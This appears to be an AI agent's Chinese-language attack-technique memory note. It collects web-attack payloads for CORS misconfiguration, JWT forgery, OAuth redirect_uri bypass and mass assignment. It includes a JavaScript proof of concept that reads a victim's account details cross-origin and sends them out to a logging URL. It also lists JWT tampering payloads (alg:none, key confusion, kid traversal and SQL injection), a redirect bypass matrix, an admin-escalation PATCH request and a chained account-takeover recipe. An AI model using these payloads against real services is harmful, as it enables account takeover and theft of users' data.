---
name: cors-jwt-oauth-enhanced
description: ★CORS+JWT+OAuth+Mass Assignment 2024-2025最新攻击技法 v1.0★
metadata: 
  node_type: memory
  type: reference
  updated: 2026-06-14
  originSessionId: bdac0d2f-c6d6-4ba4-9bc9-5522548c5f5b
---

# CORS + JWT + OAuth + Mass Assignment 增强技法 v1.0

## CORS: ACAO:* + ACAC:true = CRITICAL

```
检测: Origin: https://example.com → ACAO: https://example.com + ACAC: true = 可被跨域读
CVEs: CVE-2025-53092(Strapi 6.5), CVE-2025-51605(Shopizer 8.1), CVE-2025-62523(PILOS)
```

### PoC
```html
<script>
fetch('https://example.com/accountDetails', {credentials:'include'})
  .then(r=>r.text()).then(d=>fetch('https://example.com/log?d='+btoa(d)));
</script>
```

### 组合技
```
CORS全开 + OAuth redirect_uri未验证 + API未授权 = 完整ATO链
→ 恶意页面 → OAuth劫持拿code → CORS跨域读token → API未授权拿数据
```

## JWT: 2025最新CVE速查

| CVE | 库 | 版本 | CVSS |
|-----|-----|------|------|
| CVE-2025-4692 | python-jose | ≤3.3.0 | 9.1 |
| CVE-2025-30144 | Spring Security JOSE | - | 8.8 |
| CVE-2025-27371 | golang-jwt v4 | - | 8.5 |
| CVE-2025-65945 | node-jws | ≤3.2.2/4.0.0 | Critical |

### 攻击链速查
```
alg:none → 签名验证跳过
RS256→HS256 → 公钥当HMAC密钥, 从/.well-known/jwks.json拿公钥
kid: ../../dev/null → 空密钥HMAC
kid: ' UNION SELECT 'pwned'-- → SQLi注入密钥
jku: https://example.com/jwks.json → 自部署密钥
sig2n Docker → 两JWT反推RSA公钥 (无密钥泄露场景)
```

## OAuth redirect_uri绕过

### 2024-2025最新CVE
```
CVE-2024-52289 Authentik: RegEx绕过 → /../ 路径穿越 → ATO
CVE-2024-35133 IBM: userinfo绕过 → https://[REDACTED-EMAIL] → 8.2 CVSS
CVE-2025-59426 lobe-chat: X-Forwarded-Host注入 → Open Redirect
```

### 绕过矩阵
```
https://example.com                          # 完全外域
https://example.com               # 子域名混淆
https://[REDACTED-EMAIL]               # userinfo绕过
https://example.com/../example.com            # 路径穿越
https://[REDACTED-EMAIL]            # URL编码绕过
//example.com                                # 协议相对
https://example.com/?redirect=example.com     # 开放重定向链
```

## Mass Assignment (OWASP BLA3:2025)

```
PATCH /api/users/123
{"role":"admin", "is_superuser":true, "balance":999999}
→ 后端直接绑定到Model → 提权/改余额

CVE-2024-13275 Langflow: is_superuser:true → 低权限→超管
```

### 检测方法
```
1. GET /api/users/123 → 看返回哪些字段(chosen_discount, role_id...)
2. PATCH /api/users/123 → 加这些字段 → 看是否生效
3. OpenAPI spec提取所有properties做wordlist
4. Arjun/Param Miner fuzz隐藏参数
```

Related: [[oauth-sso-attack-skill]] [[jsonp-cors-hijacking-skill]], [[api-finder-skill]], [[chain-attack-templates]]
